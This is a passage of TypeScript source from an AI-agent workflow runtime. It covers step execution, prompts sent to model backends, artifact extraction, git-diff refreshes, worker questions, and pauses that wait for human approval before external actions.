    if (!places || !run || !worksInCheckout(run)) return this.chatWithRunNow(args);
    const key = `chat:${randomUUID()}`;
    await places.take(key);
    try {
      return await this.chatWithRunNow(args);
    } finally {
      places.release(key);
    }
  }

  private async chatWithRunNow(args: { runId: UUID; text: string; attachments?: Attachment[]; timeoutMs?: number; stepId?: string }): Promise<{ ok: true; reply: string } | { ok: false; error: string }> {
    const target = this.chatTarget(args.runId, args.stepId);
    if (!target.ok) return target;
    const { run, step, participant, convId, key } = target;
    const participantId = participant.id;
    // Its events route back to this run again: a finished run's
    // conversations may have been let go.
    this.convIdToRun.set(convId, run.id);
    this.latestAssistantTextByParticipant.delete(key);
    const drained = new Promise<void>((resolve) => {
      const timeout = setTimeout(() => {
        if (this.finalizeWaiters.get(key)) {
          this.finalizeWaiters.delete(key);
          resolve();
        }
      }, args.timeoutMs ?? 15 * 60_000);
      timeout.unref?.();
      this.finalizeWaiters.set(key, () => {
        clearTimeout(timeout);
        resolve();
      });
    });
    this.noteConvModel(convId, participant.backend, effectiveParticipantModel(run, participantId));
    const sent = this.runner.send({
      conversationId: convId,
      prompt: args.text,
      attachments: args.attachments,
      backend: participant.backend,
      cwd: run.projectPath,
      sandboxFsWrites: this.sandboxFlowWrites(run),
      allowedDirs: this.runAllowedDirs(run),
      model: effectiveParticipantModel(run, participantId),
      permissionMode: this.resolvePermissionMode(run, step, participant.backend),
      effortLevel: stepEffortFor(step, participant.backend),
      chrome: this.browseFor(run, participant.backend),
      reviewBackend: null,
      reviewMode: null,
      reviewModel: null,
      reviewPersona: null,
      enabledTools: participant.backend === 'ollama' ? [] : undefined,
    });
    if (!sent.ok) {
      this.finalizeWaiters.delete(key);
      return { ok: false, error: sent.error };
    }
    run.lastUserTurnAt = Date.now();
    this.checkpoint(run);
    this.emitRunUpdate(run);
    await drained;
    const reply = this.latestAssistantTextByParticipant.get(key)?.trim();
    return reply ? { ok: true, reply } : { ok: false, error: 'It ended without saying anything.' };
  }

  /// Whether a finished run can be spoken to now (`chatWithRun`), asked
  /// before anything else is started on the strength of it.
  canChatWithRun(runId: UUID, stepId?: string): { ok: true } | { ok: false; error: string } {
    const target = this.chatTarget(runId, stepId);
    return target.ok ? { ok: true } : target;
  }

  private chatTarget(
    runId: UUID,
    stepId?: string,
  ): { ok: true; run: FlowRun; step: FlowStep; participant: FlowRun['flowSnapshot']['participants'][number]; convId: UUID; key: string } | { ok: false; error: string } {
    const run = this.runs.get(runId);
    if (!run) return { ok: false, error: `Run ${runId} not found.` };
    if (run.state.kind !== 'done' && run.state.kind !== 'archived') return { ok: false, error: 'That run is not finished.' };
    const step = stepId
      ? run.flowSnapshot.steps.find((s) => s.id === stepId && run.conversationIds[stepParticipantKey(s)])
      : [...run.flowSnapshot.steps].reverse().find((s) => run.conversationIds[stepParticipantKey(s)]);
    if (!step) return { ok: false, error: stepId ? `Step "${stepId}" of that run has no conversation to continue.` : 'Nobody in that run has a conversation to continue.' };
    const participantId = stepParticipantKey(step);
    const participant = run.flowSnapshot.participants.find((p) => p.id === participantId);
    const convId = run.conversationIds[participantId];
    if (!participant || !convId) return { ok: false, error: 'Nobody in that run has a conversation to continue.' };
    // A finished run's checkouts may already be swept: refuse, and the
    // front door hands the follow-up to the worker instead.
    if (![run.projectPath, ...this.runAllowedDirs(run)].every((d) => !d || existsSync(d))) return { ok: false, error: 'That run’s folders were cleaned up.' };
    const key = `${run.id}:${participantId}`;
    if (this.finalizeWaiters.has(key)) return { ok: false, error: 'It is still answering the last message.' };
    return { ok: true, run, step, participant, convId, key };
  }

  /// Wait for a place among the server's code runs. False when the run was
  /// stopped, or moved to another step, while it waited.
  private async waitForPlace(run: FlowRun, stepId: string, places: CodePlaces): Promise<boolean> {
    run.waitingForPlace = Date.now();
    log('info', 'flows.runtime', `run=${run.id} step=${stepId} waits for a place: ${places.running} going, the limit is ${places.cap}`);
    this.emitRunUpdate(run);
    const got = await places.take(run.id);
    const now = this.runs.get(run.id);
    if (!now) {
      places.release(run.id);
      return false;
    }
    if (!got || now.state.kind !== 'running' || now.state.currentStepId !== stepId) return false;
    delete now.waitingForPlace;
    return true;
  }

  private async executeStep(runId: UUID, stepId: string): Promise<void> {
    let run = this.runs.get(runId);
    if (!run) return;
    const step = run.flowSnapshot.steps.find(s => s.id === stepId);
    if (!step) {
      this.failRun(run, `Step "${stepId}" not found in flow.`);
      return;
    }

    // Only with a place among the server's code runs, or its light ones for a
    // worker's run with no checkout. Every way on (a first step, a resume, a re-run, a restart) comes
    // through here. Not awaited when it has one, so the step starts at once.
    const places = worksInCheckout(run) ? this.codePlaces : run.workerId ? this.lightPlaces : undefined;
    if (places && !places.tryTake(runId) && !(await this.waitForPlace(run, stepId, places))) return;

    if (this.toReady(run).length && stepNeedsRepos(step)) {
      this.readyingRuns.add(runId);
      try {
        await this.readyRepos(run);
      } finally {
        this.readyingRuns.delete(runId);
      }
      const now = this.runs.get(runId);
      if (now?.state.kind !== 'running' || now.state.currentStepId !== stepId) return;
      run = now;
    }

    // NOTE: pre-step pause is handled by `advanceAfterStep` (after the
    // prior step finishes) and by `resumeRun` (transitioning out of the
    // pause). Re-checking `step.pauseBefore` here would re-pause the run
    // every time the user hits Continue, leaving the build step stuck.

    // Find or mint the participant's hidden Conversation. Each
    // participant has ONE conv across the whole run; multiple steps
    // assigned to the same participant share it, so the planner remembers
    // its plan when it later reviews. If the participant's id can't be
    // resolved to a real participant, fall back to a per-step conv to
    // avoid hanging the run.
    const participantId = stepParticipantKey(step);
    // Declared wider than the map's value type: the Ollama reset below clears
    // this back to `undefined` to force a fresh conv, and the `if (!convId)`
    // mint that follows narrows it to a real id again before it is used.
    let convId: UUID | undefined = run.conversationIds[participantId];

    // …except on Ollama, where a participant gets a fresh conversation for
    // each NEW step. The shared-conv design buys continuity and prompt-cache
    // hits on the cloud backends. Locally it buys neither and costs a great
    // deal: the Ollama path replays the entire prior transcript on every
    // round, so step N+1 opens with step N's instructions still in context —
    // including its `<output name="…">` contract. Observed with gemma4:26b: a
    // test step (output `test_report.md`) reading the build step's prompt
    // (output `diff`) reasoned itself to a standstill — "This implies I can't
    // have both `<output name="diff">` and `<output name="test_report.md">`"
    // — and never emitted either. It was right; we had handed it two
    // contradictory contracts. Nothing is lost by starting clean: a step's
    // inputs are passed as artifacts in its own prompt.
    //
    // Keyed by step so a RETRY of the same step keeps its conversation — a
    // retry genuinely wants the failed attempt and the rejection feedback in
    // context, and its contract is unchanged.
    const stepConvKey = `${participantId}:${step.id}`;
    const stepBackend = resolveRunStepModel(run, step).backend;
    if (
      ollamaConvNeedsReset({
        backend: stepBackend,
        openedFor: convId ? this.ollamaConvStepKeys.get(convId) : undefined,
        wantedFor: stepConvKey,
      })
    ) {
      convId = undefined;
    }

    if (!convId) {
      convId = randomUUID();
      run.conversationIds[participantId] = convId;
    }
    if (stepBackend === 'ollama') this.ollamaConvStepKeys.set(convId, stepConvKey);
    this.convIdToRun.set(convId, runId);
    // Fresh buffer for this step's turn — the conv may already have
    // earlier steps' transcripts inside it, but artifact extraction
    // should only see what THIS step produces.
    // Every fresh attempt at a step gets its own missing-`<output>` nudge.
    this.reaskCounts.delete(`${runId}:${step.id}`);
    this.pointerRejections.delete(`${runId}:${step.id}`);
    this.stepBuffers.set(runId, {
      assistantText: '',
      usage: { inputTokens: 0, outputTokens: 0, cacheReadInputTokens: 0, cacheCreationInputTokens: 0 },
      costUSD: 0,
    });

    // A participant can edit the worktree from hijack chat while the run is
    // paused (most notably: the premium verifier fixes its own findings after
    // exhausting on_fail retries). The stored diff artifact is a snapshot
    // from the last normal producer-step boundary, so it is stale after that
    // chat. Refresh diff inputs at CONSUMPTION time before building either
    // the model prompt or its attachment. This makes "fix it, then re-run
    // Verify" review the files that are actually on disk without forcing the
    // user to re-run the implementation step first.
    // Read off `run` here rather than inside the callback: `run` is a `let`
    // reassigned just below, so TS drops its non-null narrowing across the
    // closure boundary.
    const artifactsBeforeRefresh = run.artifacts;
    if (step.inputs.some((ref) => ref !== FLOW_USER_PROMPT_REF && artifactsBeforeRefresh[ref]?.kind === 'diff')) {
      await this.refreshDiffInputsFromWorktree(run, step);
      const refreshedRun = this.runs.get(runId);
      if (refreshedRun?.state.kind !== 'running' || refreshedRun.state.currentStepId !== stepId) return;
      run = refreshedRun;
    }

    const prompt = this.buildStepPrompt(run, step);
    const attempt: FlowStepAttempt & { stepId: string } = {
      stepId: step.id,
      startedAt: Date.now(),
      conversationId: convId,
    };
    run.attempts.push(attempt);
    // Start the silence clock at the send, not at the first event: a send
    // that never produces one is exactly the case the watchdog exists for.
    this.stepActivity.set(runId, Date.now());
    this.ensureStepWatchdog();
    this.emitRunUpdate(run);

    const stepModel = resolveRunStepModel(run, step);
    // Visible-bubble text — the cleaner view of the same step request,
    // formatted as markdown so the user sees:
    //   - their request prominently
    //   - inputs rendered as headed sections (markdown bodies render as
    //     real markdown via UserBubble's flow renderer)
    // The model still receives the full `prompt` with role + contract,
    // so behavior doesn't change.
    const displayText = this.buildStepDisplayText(run, step);
    const spentSteer = run.pendingSteer;
    if (spentSteer) {
      delete run.pendingSteer;
      this.checkpoint(run);
      // The pill in SteerBanner is driven by `pendingSteer`; without this
      // it keeps claiming "queued" for the whole step that just spent it.
      this.emitRunUpdate(run);
    }
    // Both builders have read it — this attempt owns the feedback, so a
    // later step (or a manual re-run) doesn't get a stale rejection notice.
    if (this.retryFeedback.get(runId)?.targetStepId === step.id) {
      this.retryFeedback.delete(runId);
    }
    if (this.workerAnswerFeedback.get(runId)?.stepId === step.id) {
      this.workerAnswerFeedback.delete(runId);
    }
    // Launch attachments ride along with the step(s) that consume the
    // user's prompt — typically just the first / planning step.
    const attachments = step.inputs.includes(FLOW_USER_PROMPT_REF)
      ? this.pendingAttachments.get(runId)
      : undefined;
    this.noteConvModel(convId, stepModel.backend, stepModel.model);
    const sendResult = this.runner.send({
      conversationId: convId,
      prompt,
      displayText,
      attachments,
      backend: stepModel.backend,
      cwd: run.projectPath,
      sandboxFsWrites: this.sandboxFlowWrites(run),
      allowedDirs: this.runAllowedDirs(run),
      model: stepModel.model,
      permissionMode: this.resolvePermissionMode(run, step),
      // Runtime-driven, not a user hijack — see SendArgs.flowStep.
      flowStep: true,
      chrome: this.browseFor(run, stepModel.backend),
      turbo: step.turbo,
      effortLevel: stepEffortFor(step, stepModel.backend),
      reviewBackend: step.rebound?.critic.backend ?? null,
      reviewMode: step.rebound?.mode ?? null,
      reviewModel: step.rebound?.critic.model ?? null,
      reviewPersona: step.rebound?.persona ?? null,
      // `max_iters` is the step's round budget. The runner already caps
      // collab ping-pong at `collabMaxTurns`; without passing it here the
      // budget silently fell back to the interactive default of 3, so a
      // step asking for 1 round got 3 and a step asking for 5 got 3.
      // `review` mode ignores this by design — its round count is fixed
      // (see the round gate in runner.sendClaude and friends).
      collabMaxTurns: step.rebound?.maxIters ?? null,
      ...this.stepToolArgs(run, step),
    });
    if (!sendResult.ok) {
      this.finishAttempt(run, step.id, { outcome: 'error', errorMessage: sendResult.error });
      // The send never reached the model, so the steer was not spent. Put it
      // back — otherwise the next Continue runs without the user's correction
      // and says nothing about having dropped it.
      if (spentSteer) {
        run.pendingSteer = spentSteer;
        this.checkpoint(run);
        this.emitRunUpdate(run);
      }
      this.handleStepFailure(runId, step, sendResult.error);
      return;
    }

    // The step is now generating, which is the cheapest moment in the whole
    // run to pay for the NEXT participant's cold start.
    this.prewarmNextParticipant(run, step);
  }

  /// Replace each diff-kind artifact consumed by `step` with a fresh
  /// cumulative worktree diff. Other artifact types remain historical
  /// outputs: only a diff has an authoritative representation on disk that
  /// can be safely regenerated after out-of-band edits such as hijack chat.
  private async refreshDiffInputsFromWorktree(run: FlowRun, step: FlowStep): Promise<void> {
    const refs = step.inputs.filter((ref) => ref !== FLOW_USER_PROMPT_REF);
    const diffRefs = refs.filter((ref) => run.artifacts[ref]?.kind === 'diff');
    if (diffRefs.length === 0) return;

    const liveDiff = await computeRunDiffForRun(run);
    if (liveDiff === null) return;

    const producedAt = Date.now();
    for (const ref of diffRefs) {
      const existing = run.artifacts[ref];
      if (!existing || existing.body === liveDiff) continue;
      const refreshed = { ...existing, body: liveDiff, producedAt };
      run.artifacts[ref] = refreshed;
      this.emit({ type: 'flowArtifactProduced', runId: run.id, artifact: capArtifact(refreshed) });
    }
  }

  /// Release a conversation's process if it is still an unused prewarm.
  /// Called wherever a run stops advancing: the step a warm-up was
  /// speculating on may never arrive, and an unused process holds no state
  /// worth keeping. Never touches a conversation that has actually run.
  private dropPrewarmed(convId: UUID): void {
    try {
      this.runner.dropIfPrewarmed(convId);
    } catch {
      // best-effort
    }
  }

  /// Start the next step's backend process while the current step is still
  /// generating, so its first turn doesn't pay CLI startup on the critical
  /// path. Steps run strictly in order, so "next" is simply the following
  /// entry — and each participant keeps one conversation for the whole run,
  /// so this only ever fires the first time a participant comes up.
  ///
  /// Deliberately narrow, because a warm-up that guesses wrong costs a
  /// process:
  ///   - A participant that already has a conversation is skipped. It either
  ///     has a live process already or a session to resume, and prewarm
  ///     spawns without a resume hint — warming it would risk handing the
  ///     step a context-free session in exchange for nothing.
  ///   - A step with any pause boundary is skipped. The run is about to stop for a
  ///     human, and "a while" is not a latency window worth holding a CLI
  ///     open for.
  ///
  /// Everything the spawn needs — model, permission mode, cwd — is derived
  /// from the flow snapshot and the run, so it is knowable now and matches
  /// what `executeStep` will ask for. If the user retargets the participant
  /// mid-run anyway, `sendSubprocess` sees the param change and respawns,
  /// exactly as it would have without the warm-up.
  private prewarmNextParticipant(run: FlowRun, step: FlowStep): void {
    const idx = run.flowSnapshot.steps.findIndex((s) => s.id === step.id);
    const next = idx >= 0 ? run.flowSnapshot.steps[idx + 1] : undefined;
    if (!next || pauseReasonBeforeStep(run, next)) return;
    const participantId = stepParticipantKey(next);
    if (run.conversationIds[participantId]) return;
    const stepModel = resolveRunStepModel(run, next);
    if (stepModel.backend === 'ollama') return;

    // Mint the conversation now so `executeStep` finds the warm process
    // under the same id instead of spawning a second one.
    const convId = randomUUID();
    run.conversationIds[participantId] = convId;
    this.convIdToRun.set(convId, run.id);
    this.runner.prewarm({
      conversationId: convId,
      prompt: '',
      backend: stepModel.backend,
      cwd: run.projectPath,
      sandboxFsWrites: this.sandboxFlowWrites(run),
      allowedDirs: this.runAllowedDirs(run),
      model: stepModel.model,
      permissionMode: this.resolvePermissionMode(run, next),
      turbo: next.turbo,
      effortLevel: stepEffortFor(next, stepModel.backend),
      chrome: this.browseFor(run, stepModel.backend),
      reviewBackend: null,
      reviewMode: null,
      reviewModel: null,
      reviewPersona: null,
      // The same tools the step's send will carry, so the send finds a
      // process launched exactly as it would launch one, and reuses it.
      ...this.stepToolArgs(run, next),
    });
  }

  private async onStepFinished(runId: UUID, stepId: string): Promise<void> {
    try {
    let run = this.runs.get(runId);
    if (!run) return;
    const step = run.flowSnapshot.steps.find(s => s.id === stepId);
    if (!step) return;
    // The externalAction approval lasts one step: consumed the moment the step
    // it was granted for finishes, so it can never carry into whichever step
    // runs next. See resumeRunInner (where it's set) and resolvePermissionMode
    // / observeEvent (where it's consulted).
    if (run.externalActionApprovedStepId === stepId) {
      delete run.externalActionApprovedStepId;
    }
    const buf = this.stepBuffers.get(runId);
    const text = buf?.assistantText ?? '';

    const artifactKind = detectArtifactKind(step.output);
    let artifactBody = this.resolveArtifactBody(run, text, step.output, step.id);

    /// This step's own change, measured off the previous diff step's
    /// snapshot. Computed at most once per step: `computeIncrementalDiffForRun`
    /// ADVANCES that snapshot as a side effect, so calling it twice would
    /// report the second call as an empty increment.
    let incrementalDiff: string | null = null;

    // No <output> wrapper is not automatically a failed step: for a local
    // diff step the work may already be on disk. See canSynthesizeDiffFromTree.
    // The body assigned here is only a placeholder — the diff-kind branch
    // below overwrites it with the real filesystem diff, which is what the
    // artifact would have carried even had the model emitted a perfect block.
    const pendingQuestion = artifactBody === null && run.workerId ? extractWorkerQuestion(text) : null;
    if (
      canSynthesizeDiffFromTree({
        hasOutputBlock: artifactBody !== null,
        kind: artifactKind,
        backend: resolveRunStepModel(run, step).backend,
      })
    ) {
      // No `git status` precheck: computeIncrementalDiffForRun already runs
      // `git diff` and returns empty for a clean tree, so the precheck was a
      // second blocking spawn that answered a question the diff answers.
      incrementalDiff = this.computeIncrementalDiffForRun(run);
      if (treeChanged(incrementalDiff)) artifactBody = '';
    }

    if (artifactBody === null || (pendingQuestion && artifactBody === '')) {
      const question = pendingQuestion;
      if (question && this.workerSupervisor) {
        const usageTotals = buf
          ? {
              usage: { ...buf.usage },
              costUSD: buf.costUSD > 0 ? buf.costUSD : undefined,
            }
          : {};
        this.finishAttempt(run, step.id, { outcome: 'question', ...usageTotals });
        const exchange: FlowWorkerExchange = {
          id: randomUUID(),
          stepId: step.id,
          participantId: stepParticipantKey(step),
          askedAt: Date.now(),
          question,
          status: 'asking',
        };
        run.workerExchanges = [...(run.workerExchanges ?? []), exchange].slice(-50);
        this.emitRunUpdate(run);
        this.checkpoint(run);

        let lastSuccess = -1;
        for (let i = run.attempts.length - 1; i >= 0; i -= 1) {
          const attempt = run.attempts[i];
          if (attempt.stepId === step.id && attempt.outcome === 'success') {
            lastSuccess = i;
            break;
          }
        }
        const rounds = run.attempts
          .slice(lastSuccess + 1)
          .filter((attempt) => attempt.stepId === step.id && attempt.outcome === 'question')
          .length;
        if (rounds > FlowRuntimeImpl.MAX_WORKER_QUESTION_ROUNDS) {
          exchange.status = 'escalated';
          exchange.answeredAt = Date.now();
          exchange.note = `The flow asked more than ${FlowRuntimeImpl.MAX_WORKER_QUESTION_ROUNDS} follow-up questions.`;
          run.state = { kind: 'paused', nextStepId: step.id, reason: 'needsInput' };
          this.emitRunUpdate(run);
          this.checkpoint(run);
          return;
        }

        void this.resolveWorkerQuestion(run, step, exchange);
        return;
      }
      // Before failing on a formatting slip, ask once for the block itself.
      // The work is usually DONE at this point — written to a file, or
      // narrated in the reply — and only the wrapper is missing, so pausing
      // the run here spends the user's attention on something the model can
      // fix in one cheap turn.
      const reasked = this.reaskMissingOutput(run, step, text);
      log(
        'info',
        'flows.runtime',
        `run=${runId} step=${step.id} conv=${run.conversationIds[stepParticipantKey(step)] ?? '-'} no <output name="${step.output}"> in ${text.length} chars; ${reasked ? 'asked for it again' : 'failing the step'}`,
      );
      if (reasked) return;
      // No <output> block — treat as failure so onFail policy decides.
      this.finishAttempt(run, step.id, {
        outcome: 'error',
        errorMessage: `Step "${step.id}" produced no <output name="${step.output}"> block.`,
      });
      this.handleStepFailure(runId, step, `missing <output name="${step.output}"> in assistant text`);
      return;
    }

    const kind = artifactKind;
    // For diff-kind artifacts, prefer the real filesystem diff over
    // whatever the model emitted. Models — especially smaller local
    // ones — routinely narrate ("Added [path](...)" bullet lists)
    // instead of producing valid unified-diff output, which makes the
    // resulting artifact useless for review or downstream piping.
    // Computing it from the worktree against `baselineCommit` guarantees
    // it reflects what actually changed on disk.
    // For diffs the artifact handed downstream (`run.artifacts[name]`) is
    // the CUMULATIVE worktree diff — review/test/ship steps want the whole
    // change so far as context. But the body we DISPLAY for this step is
    // only its INCREMENTAL change, so a flow with several diff steps doesn't
    // show the same growing blob over and over. Both come from the real
    // filesystem rather than the model's narration.
    let body = artifactBody;
    let displayBody = artifactBody;
    if (kind === 'diff') {
      const realDiff = await computeRunDiffForRun(run);
      const refreshedRun = this.runs.get(runId);
      if (refreshedRun?.state.kind !== 'running' || refreshedRun.state.currentStepId !== stepId) return;
      run = refreshedRun;
      if (realDiff !== null) body = realDiff;
      // Already measured above on the synthesize-from-tree path; measuring
      // again would advance the snapshot past this step's own change.
      const incremental = incrementalDiff ?? this.computeIncrementalDiffForRun(run);
      // Fall back to the cumulative diff when an incremental can't be
      // computed (non-git cwd, or snapshot lost across a restart).
      displayBody = incremental ?? body;
    }

    const artifact: FlowArtifact = {
      name: step.output,
      kind,
      body,
      producedByStepId: step.id,
      producedAt: Date.now(),
    };
    run.artifacts[step.output] = artifact;
    // Capped like every run update: the full body stays in `run.artifacts`.
    this.emit({ type: 'flowArtifactProduced', runId, artifact: capArtifact(artifact) });
    // Per-step display copy. Same as `artifact` for everything except
    // diffs, where the body is this step's increment (see above).
    const displayArtifact: FlowArtifact =
      displayBody === body ? artifact : { ...artifact, body: displayBody };
    const usageTotals = buf
      ? {
          usage: { ...buf.usage },
          costUSD: buf.costUSD > 0 ? buf.costUSD : undefined,
        }
      : {};
    this.finishAttempt(run, step.id, {
      outcome: 'success',
      artifact: displayArtifact,
      ...usageTotals,
    });
    // The worker's own headline for the digest, when its last step wrote one.
    if (run.workerId && run.flowSnapshot.steps[run.flowSnapshot.steps.length - 1]?.id === step.id) {
      const digest = parseRunDigest(text);
      if (digest) run.digest = digest;
    }
    // Step boundary: artifact extracted, ready to advance. Persist NOW so
    // an unexpected exit between here and the next step start can be
    // resumed: on restart the run will be in `paused` (set by
    // advanceAfterStep below if there's another step) or `done`.
    this.checkpoint(run);

    // Verdict gate: a built-in or explicit custom review produced its
    // artifact cleanly, but if the verdict isn't an approval the flow must NOT roll on to
    // downstream steps (tests/push) over disapproved work. Route it through
    // the normal `on_fail` policy — pause by default, or `goto` to loop
    // back to an earlier step the user wired up. The artifact itself is
    // already recorded above, so the user sees the rejecting review.
    if (verdictGateStopsRun(run, step) && !isReviewApproved(body)) {
      const gist = summarizeReviewRejection(body);
      this.handleStepFailure(
        runId,
        step,
        `Reviewer step "${step.id}" did not approve (no "APPROVED" verdict in ${step.output})` +
          (gist ? ` — ${gist}` : '') +
          '.',
      );
      return;
    }

    this.advanceAfterStep(runId, step.id);
    } finally {
      this.completingSteps.delete(`${runId}:${stepId}`);
    }
  }

  private async resolveWorkerQuestion(
    runAtAsk: FlowRun,
    step: FlowStep,
    exchangeAtAsk: FlowWorkerExchange,
  ): Promise<void> {
    const supervisor = this.workerSupervisor;
    if (!supervisor || !runAtAsk.workerId) return;

    let result: FlowWorkerQuestionResult;
    try {
      result = await supervisor({
        workerId: runAtAsk.workerId,
        workerName: runAtAsk.workerName,
        flowName: runAtAsk.flowSnapshot.name,
        runTitle: runAtAsk.title ?? runAtAsk.orchestrationItemTitle,
        projectPath: runAtAsk.projectPath,
        userPrompt: runAtAsk.userPrompt,
        step: {
          id: step.id,
          role: step.role,
          systemPromptOverride: step.systemPromptOverride,
          inputs: step.inputs,
          output: step.output,
        },
        question: exchangeAtAsk.question,
        artifacts: Object.values(runAtAsk.artifacts).map((artifact) => ({
          name: artifact.name,
          body: artifact.body.slice(0, 20_000),
          producedByStepId: artifact.producedByStepId,
        })),
      });
    } catch (err) {
      result = { kind: 'error', error: err instanceof Error ? err.message : String(err) };
    }

    // The user may have aborted/deleted the run while its Worker was thinking.
    const run = this.runs.get(runAtAsk.id);
    if (!run) return;
    const exchange = run.workerExchanges?.find((x) => x.id === exchangeAtAsk.id);
    if (!exchange || exchange.status !== 'asking') return;
    if (run.state.kind !== 'running' || run.state.currentStepId !== step.id) return;

    exchange.answeredAt = Date.now();
    if (result.kind === 'answer' && result.answer.trim()) {
      exchange.status = 'answered';
      exchange.answer = result.answer.trim();
      if (result.answeredBy) exchange.answeredBy = result.answeredBy;
      this.workerAnswerFeedback.set(run.id, {
        stepId: step.id,
        exchangeId: exchange.id,
        question: exchange.question,
        answer: exchange.answer,
      });
      this.emitRunUpdate(run);
      this.checkpoint(run);
      void this.executeStep(run.id, step.id);
      return;
    }

    exchange.status = result.kind === 'escalate' ? 'escalated' : 'failed';
    exchange.note =
      result.kind === 'escalate'
        ? result.reason
        : result.kind === 'error'
          ? result.error
          : 'The Worker returned an empty answer.';
    run.state = { kind: 'paused', nextStepId: step.id, reason: 'needsInput' };
    this.emitRunUpdate(run);
    this.checkpoint(run);
  }

  private advanceAfterStep(runId: UUID, finishedStepId: string): void {
    const run = this.runs.get(runId);
    if (!run) return;
    if (run.state.kind !== 'running' || run.state.currentStepId !== finishedStepId) return;
    // A step can delete the run's own worktree (it committed into the main
    // checkout instead). Rebind now, before the next step or a participant
    // chat tries to spawn there.
    recoverMissingWorktree(run);
    const idx = run.flowSnapshot.steps.findIndex(s => s.id === finishedStepId);
    const next = run.flowSnapshot.steps[idx + 1];
    if (!next) {
      run.state = { kind: 'done', success: true };
      delete run.pendingSteer; // no step left to carry it
      delete run.holdRequested; // nothing left to stop before
      this.emitRunUpdate(run);
      this.checkpoint(run); // terminal — save final state
      return;
    }
    // Its batch was paused while this step ran. Stop here, at the boundary,
    // rather than starting the next step. Checked BEFORE the gates below:
    // the resume re-runs them (see resumeRunInner), so nothing is skipped.
    if (run.holdRequested) {
      delete run.holdRequested;
      run.state = { kind: 'paused', nextStepId: next.id, reason: 'held' };
      this.emitRunUpdate(run);
      this.checkpoint(run);
      return;
    }
    if (next.onlyIfChanged) {
      void this.enterIfChanged(runId, finishedStepId, next);
      return;
    }
    this.enterStep(run, next);
  }

  /// Start `next` — or skip it, when the run changed nothing that it checks.
  /// Measured before the gates, so a skipped check never asks for approval.
  private async enterIfChanged(runId: UUID, finishedStepId: string, next: FlowStep): Promise<void> {
    let changed: boolean;
    try {
      const run = this.runs.get(runId);
      changed = run ? await runChangedBeyondNotes(run) : true;
    } catch (err) {
      log('warn', 'flows', `Could not measure run ${runId}'s changes; running ${next.id}`, err);
      changed = true;
    }
    const run = this.runs.get(runId);
    if (!run || run.state.kind !== 'running' || run.state.currentStepId !== finishedStepId) return;
    if (changed) {
      this.enterStep(run, next);
      return;
    }
    log('info', 'flows', `Run ${runId}: skipped ${next.id}, nothing changed in the repo to check.`);
    run.state = { kind: 'running', currentStepId: next.id };
    this.advanceAfterStep(runId, next.id);
  }

  private enterStep(run: FlowRun, next: FlowStep): void {
    const runId = run.id;
    // Worker-owned runs always stop before effects outside the run cwd.
    // This is independent of tool permissions: local edits/tests stay fully
    // autonomous, while pushes/messages/ticket updates require one explicit
    // approval. An authored pause_before remains an additional checkpoint.
    const pauseReason = pauseReasonBeforeStep(run, next);
    if (pauseReason) {
      run.state = { kind: 'paused', nextStepId: next.id, reason: pauseReason };
      notePause(run, next.id, pauseReason);
      this.emitRunUpdate(run);
      this.checkpoint(run); // boundary — paused state is resumable across restart
      return;
    }
    run.state = { kind: 'running', currentStepId: next.id };
    this.emitRunUpdate(run);
    void this.executeStep(runId, next.id);
  }

  /// Resolve a step's artifact body from its final message, in priority
  /// order: the strict inline block, then the pointer form, then — only if a
  /// pointer was claimed and could not be honoured — whatever body was typed
  /// alongside it. Everything failing leaves `null`, which is the same "no
  /// output" the reask and on_fail paths already handle.
  ///
  /// The pointer is gated on the run having produced the file: first on the
  /// attempt's mtime floor (see `readArtifactFile`), and failing that on git
  /// showing it among the run's own changes (see `pathChangedInRun`).
  ///
  /// A rejected pointer is remembered per step so `reaskMissingOutput` can
  /// tell the model why, instead of drawing the same pointer twice.
  private resolveArtifactBody(
    run: FlowRun,
    text: string,
    outputName: string,
    stepId: string,
  ): string | null {
    const key = `${run.id}:${stepId}`;
    this.pointerRejections.delete(key);
    const inline = extractOutput(text, outputName);
    if (inline !== null) return this.htmlOnDiskOverNarration(run, inline, outputName, stepId) ?? inline;
    // `url` artifacts never come from disk (see `stepAllowsFileRef`), so a
    // `file=` attribute on one is noise around a typed value, not a pointer.
    if (detectArtifactKind(outputName) === 'url') return extractOutputLooseBody(text, outputName);
    const ref = extractOutputFileRef(text, outputName);
    if (!ref) return null;
    const abs = resolveArtifactFilePath(ref, run.projectPath);
    if (!abs) {
      log('warn', 'flows.outputFile', `pointer path outside run root, ignoring: ${ref}`);
      this.pointerRejections.set(key, { path: ref, reason: 'missing' });
      return this.recoverTypedBody(text, outputName);
    }
    const attemptStartedAt = this.lastAttemptStartedAt(run, stepId);
    let read = readArtifactFile(abs, attemptStartedAt);
    // Older than this attempt, but the run's own work — the usual shape is a
    // re-run, or a step that read the file, found it already correct, and
    // changed nothing. Re-read with the floor lifted.
    //
    // `runOwnsPath` gets the RUN's start, not this attempt's: it exists
    // specifically to lift a floor a file already failed (`attemptStartedAt`
    // above), so reusing that same floor inside it would make the gitignored
    // fallback it guards permanently unreachable — an ignored file the run
    // wrote at step 1 has to still count as owned when step 4 asks.
    if (!read.ok && read.reason === 'stale' && this.runOwnsPath(run, abs, run.createdAt)) {
      read = readArtifactFile(abs, 0);
      if (read.ok) {
        log('info', 'flows.outputFile', `pointer file predates the attempt but is the run's own work: ${abs}`);
      }
    }
    if (!read.ok) {
      log('warn', 'flows.outputFile', `pointer file rejected (${read.reason}): ${abs}`);
      this.pointerRejections.set(key, { path: ref, reason: read.reason });
      return this.recoverTypedBody(text, outputName);
    }
    return read.body;
  }

  /// An HTML step told to "confirm the path and counts" when it's done will
  /// sometimes wrap that confirmation in the inline block instead of using
  /// the pointer form — and the inline form always wins, so the run ends up
  /// holding a markdown summary named `report.html` while the real page sits
  /// on disk untouched by the viewer. When the inline body carries no HTML at
  /// all and the step wrote a file by the output's own name, that file is
  /// the deliverable. Same freshness rules as a pointer, so this can never
  /// pass off a file the run didn't produce.
  private htmlOnDiskOverNarration(
    run: FlowRun,
    inline: string,
    outputName: string,
    stepId: string,
  ): string | null {
    if (!/\.html?$/i.test(outputName) || looksLikeHtml(inline)) return null;
    const abs = resolveArtifactFilePath(outputName, run.projectPath);
    if (!abs) return null;
    let read = readArtifactFile(abs, this.lastAttemptStartedAt(run, stepId));
    if (!read.ok && read.reason === 'stale' && this.runOwnsPath(run, abs, run.createdAt)) {
      read = readArtifactFile(abs, 0);
    }
    if (!read.ok || !looksLikeHtml(read.body)) return null;
    log('info', 'flows.outputFile', `inline "${outputName}" was prose, not HTML; using the file the step wrote: ${abs}`);
    return read.body;
  }

  /// Whether git in the repo holding `abs` reports it as this run's own
